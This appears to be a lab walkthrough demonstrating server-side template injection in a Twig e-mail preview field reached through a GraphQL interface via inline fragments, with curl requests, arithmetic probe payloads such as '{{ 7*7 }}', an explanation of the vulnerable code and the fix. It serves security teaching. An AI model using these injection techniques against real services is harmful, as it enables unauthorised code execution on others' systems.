# Walkthrough: Report builder e-mail templates behind an interface (GQL-02)

**Engine:** Twig 3.31.1 on PHP 8.3 (worker `api-gql-snippet`) · **Account:** `tom.becker` ·
**API:** GraphQL, `http://127.0.0.1:8580/graphql`

## 1. Find a template through the Node interface

Sign in as `tom.becker` and copy the key from **My account → API access**. The schema has no list of e-mail
templates; `search(text:)` finds customers, invoices, reports and message templates, and returns them as `Node`,
the interface every object with an ID implements:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ search(text: \"invoice\") { __typename id } }"}' | jq -c .
```

```json
{"data":{"search":[{"__typename":"EmailTemplate","id":"RW1haWxUZW1wbGF0ZTox"}]}}
```

## 2. A field the interface does not have

`EmailTemplate` has a `preview` field, but `Node` only has `id`. Asking for it on the interface is refused, and
the error says what to do:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ search(text: \"invoice\") { __typename id preview { html } } }"}' | jq -c '.errors[0].message'
```

```
"Cannot query field 'preview' on type 'Node'. Did you mean to use an inline fragment on 'CustomerDocument' or 'EmailTemplate'?"
```

Introspection shows the field and its arguments (`__type(name: "EmailTemplate") { fields { name args { name } } }`):
`preview(subject: String, body: String, customer: String)`. Its description lists the merge tags
(`{customer.first_name}`, `{invoice.number}`, …).

## 3. Select it inside an inline fragment

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ search(text: \"invoice\") { __typename id ... on EmailTemplate { key name subject } } }"}' | jq -c .
```

```json
{"data":{"search":[{"__typename":"EmailTemplate","id":"RW1haWxUZW1wbGF0ZTox","key":"invoice-issued","name":"Invoice issued","subject":"Invoice {invoice.number} from {sender.company}"}]}}
```

`node(id:)` fetches the template again by its ID; the fragment reaches `preview`, which fills a draft body with
a customer's data:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ node(id: \"RW1haWxUZW1wbGF0ZTox\") { ... on EmailTemplate { preview(body: \"Hello {customer.first_name}, your invoice {invoice.number} is attached. {{ 7*7 }}\") { subject html } } } }"}' \
  | jq -r .data.node.preview.html | grep -A1 'mail-preview__body'
```

```html
  <div class="mail-preview__body">
<p>Hello Harry, your invoice INV-2026-0162 is attached. 49</p>
```

The merge tags were filled in, and so was `{{ 7*7 }}`: the draft is compiled by a template engine.

## 4. Compute the designated value

Use the two numbers shown on the lab page (here 5181 and 3131):

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ node(id: \"RW1haWxUZW1wbGF0ZTox\") { ... on EmailTemplate { preview(body: \"Hello {customer.first_name}, {{ 5181*3131 }}\") { html } } } }"}' \
  | jq -r .data.node.preview.html | grep -A1 'mail-preview__body'
```

```html
  <div class="mail-preview__body">
<p>Hello Harry, 16221711</p>
```

The lab page reports *The server computed 5181 × 3131 = 16221711 in the api.gql.snippet response*.
`{{ 7*'7' }}` gives `49` here (Twig converts the string), where Jinja2 would print `7777777`.

## 5. Why it works

`resolve_template_preview()` sends the subject and body with the customer's sample data to the mail service
(`api.gql.snippet`). `vulnerablePreview()` turns the merge tags into Twig (`{customer.first_name}` →
`{{ customer.first_name }}`) and compiles the whole body with `$twig->createTemplate()`. Anything else in the
body that is Twig syntax is compiled with it.

## 6. The fix

Switch to the patched build and repeat step 4: the body shows `Hello Harry, {{ 5181*3131 }}`. `securePreview()`
uses the strict merge-tag renderer: the documented tags are replaced by their values, everything else stays
literal text, and nothing is compiled by Twig. Putting the field behind an interface hid it from a quick look,
not from a client.
